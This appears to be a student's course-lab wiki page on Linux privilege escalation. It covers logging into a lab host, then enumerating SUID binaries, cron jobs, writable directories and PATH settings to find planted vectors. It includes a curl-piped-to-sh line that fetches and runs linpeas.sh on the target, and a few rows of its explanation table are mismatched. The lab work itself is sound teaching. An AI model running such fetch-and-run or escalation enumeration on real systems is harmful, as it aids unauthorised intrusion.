## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Connect and Confirm
<img width="859" height="210" alt="image" src="https://github.com/user-attachments/assets/3ad5969b-2676-46ca-8087-0f8bc261084d" />

***

* Execute the following commands:
``` 
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```

<img width="1050" height="188" alt="image" src="https://github.com/user-attachments/assets/46bc0087-f19e-4486-9693-023478e662fe" />

***

# Automated Discovery: linpeas.sh
*The standard tool to run first is linpeas.sh, from the PEASS-ng project. It is a shell script that checks hundreds of common misconfigurations and prints what it finds, colour-coded by how likely each finding is to lead to root.

<img width="852" height="174" alt="image" src="https://github.com/user-attachments/assets/ce0f8d48-b29b-4c43-b8b3-6ebeefd4142c" />

***

* Run the following from the victim's shell:
```
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<img width="851" height="632" alt="image" src="https://github.com/user-attachments/assets/1cc9d447-24f8-4917-810f-5229f4b67f80" />

***

| linpeas section | Lab vector it reveals | 
| -- | -- |
| SUID binaries | V7 (/opt/lab/bin/python3 stands out from stock /usr/bin/*) |
| sudo (sudo -l output) | V2 (NOPASSWD: /usr/bin/find /opt/lab/tools/*) |
| Cron jobs & writable cron files | V1, V3, V4 (/etc/cron.d/lab-*, world-writable scripts, the missing agent binary) |
| Writable PATH dirs / PATH abuse | V5 (/etc/profile.d/lab-path.sh → /opt/lab/bin) |
| World-writable directories | V1, V4, V5, V6 (/opt/lab/bin 0777; V6's /etc/update-motd.d 777) |
| Credentials in files | (covered by general hunt; grep -r password /opt /var/www habit) |


# Manual Enumeration (the habit to teach)
* Automated tools point; you confirm by hand. Run these as bthomas. Every flag is explained below the block - an unexplained flag is an unlearned flag.

<img width="846" height="195" alt="image" src="https://github.com/user-attachments/assets/6fd758d8-3890-420e-bd40-41a52b772a32" />

***

```
id; sudo -l                                    # who am I, what can I run as root?
find / -perm -4000 -type f 2>/dev/null          # SUID binaries          → V7
ls -la /etc/cron.d/ /etc/crontab                # root-scheduled jobs    → V1, V3, V4
grep -R "" /etc/cron.d/ 2>/dev/null             # which scripts root runs
find /opt /usr/local /etc -writable -type d 2>/dev/null   # writable dirs → V1, V4, V5, V6
find /opt /etc -writable -type f 2>/dev/null    # writable root-owned files → V3
cat /etc/profile.d/*.sh                         # PATH manipulation      → V5
```

| Commands | Output |
| - | - |
| `id; sudo -l` | Search everything (/ = start at the top of the filesystem) for regular files -type f) whose permission bits include octal 4000 (-perm -4000 = the SUID bit is set). Expected output: stock files like /usr/bin/sudo, /usr/bin/su, /usr/bin/mount - and, on this lab, the anomaly /opt/lab/bin/python3. |
| `find / -perm -4000 -type f 2>/dev/null` | the numbers 0/1/2 name a program's input/output/error streams. 2>... redirects errors; /dev/null is the "throw it away" device. Without this, find floods the screen with Permission denied for system folders you cannot read. |
| `ls -la /etc/cron.d/ /etc/crontab` |  list the scheduler's job files with details. Look for anything lab-* and note the modes of the scripts they call.  |
| `grep -R "" /etc/cron.d/ 2>/dev/null` | grep searches for text; -R = recursive (walk into subfolders); the empty pattern "" matches every line. So this prints every job line in the folder - a quick way to see which scripts root runs. |
| `find /opt /usr/local /etc -writable -type d` 2>/dev/null` |  the same find, but limited to those three roots (find accepts several starting points), listing directories (-type d) that you may write to (-writable). |
| `find /opt /etc -writable -type f 2>/dev/null` | same idea for regular files. A root-owned file that you can rewrite is exactly V3. |
| `cat /etc/profile.d/*.sh` | cat prints file contents; *.sh is a glob: the shell expands it to every name ending in .sh. These files run at login and can set PATH - V5 hides here. |


### `id; sudo -l`
<img width="1031" height="158" alt="image" src="https://github.com/user-attachments/assets/b1caac0e-2c59-491d-9bcb-a0d83abc0a7a" />

### `find / -perm -4000 -type f 2>/dev/null`
<img width="518" height="489" alt="image" src="https://github.com/user-attachments/assets/51181b67-97e7-42b9-88c8-c5d47bbd6719" />

### `ls -la /etc/cron.d/ /etc/crontab`
<img width="564" height="281" alt="image" src="https://github.com/user-attachments/assets/c7749ef5-2f39-4009-8625-f63a92db85fd" />

### `grep -R "" /etc/cron.d/ 2>/dev/null`
<img width="1194" height="523" alt="image" src="https://github.com/user-attachments/assets/594c6086-f389-4729-af8c-9dc82a96008a" />

### `find /opt /usr/local /etc -writable -type d 2>/dev/null`
<img width="590" height="74" alt="image" src="https://github.com/user-attachments/assets/f7f77aa0-00a9-4b8a-a40f-0d6b920b7d72" />

### `find /opt /etc -writable -type f 2>/dev/null`
<img width="512" height="167" alt="image" src="https://github.com/user-attachments/assets/cb9a65a8-316f-4dd9-82d1-3749ac6d66d2" />

### `cat /etc/profile.d/*.sh`
<img width="650" height="404" alt="image" src="https://github.com/user-attachments/assets/83cb7717-9375-4f86-8fb6-45b7756c418e" />
